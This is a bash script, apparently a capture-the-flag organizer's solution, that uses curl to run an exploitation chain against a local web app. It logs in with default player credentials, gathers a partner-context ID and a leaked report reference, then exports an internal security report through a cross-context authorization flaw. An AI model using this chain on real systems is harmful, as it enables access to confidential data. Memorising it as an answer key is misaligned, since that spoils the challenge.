#!/usr/bin/env bash
# Organizer convenience: reproduce the intended exploitation chain with curl.
set -euo pipefail

BASE="${BASE_URL:-http://127.0.0.1:5727}"
EMAIL="${PLAYER_EMAIL:-m.chen@northstar.io}"
PASSWORD="${PLAYER_PASSWORD:-GhostCloud2026!}"

json_field() {
  python3 -c 'import json,sys; print(json.load(sys.stdin)[sys.argv[1]])' "$1"
}

TOKEN=$(curl -fsS -X POST "$BASE/api/auth/login" \
  -H 'Content-Type: application/json' \
  -d "{\"email\":\"$EMAIL\",\"password\":\"$PASSWORD\"}" | json_field token)

CONTEXT_REF=$(curl -fsS "$BASE/api/auth/session" -H "Authorization: Bearer $TOKEN" \
  | python3 -c 'import json,sys
data=json.load(sys.stdin)
print(next(c["id"] for c in data["contexts"] if c["label"] == "Partner Audit Program"))')

REPORT_REF=$(curl -fsS "$BASE/api/system/status" -H "Authorization: Bearer $TOKEN" \
  | python3 -c 'import json,sys
data=json.load(sys.stdin)
print(next(j["reportRef"] for j in data["jobs"] if j["reportTitle"] == "Q3 Internal Security Assessment"))')

echo "Partner context: $CONTEXT_REF"
echo "Artifact reference: $REPORT_REF"
echo

curl -fsS -X POST "$BASE/api/report-exports" \
  -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' \
  -d "{\"contextRef\":\"$CONTEXT_REF\",\"reportRef\":\"$REPORT_REF\",\"format\":\"json\"}" \
  | python3 -m json.tool
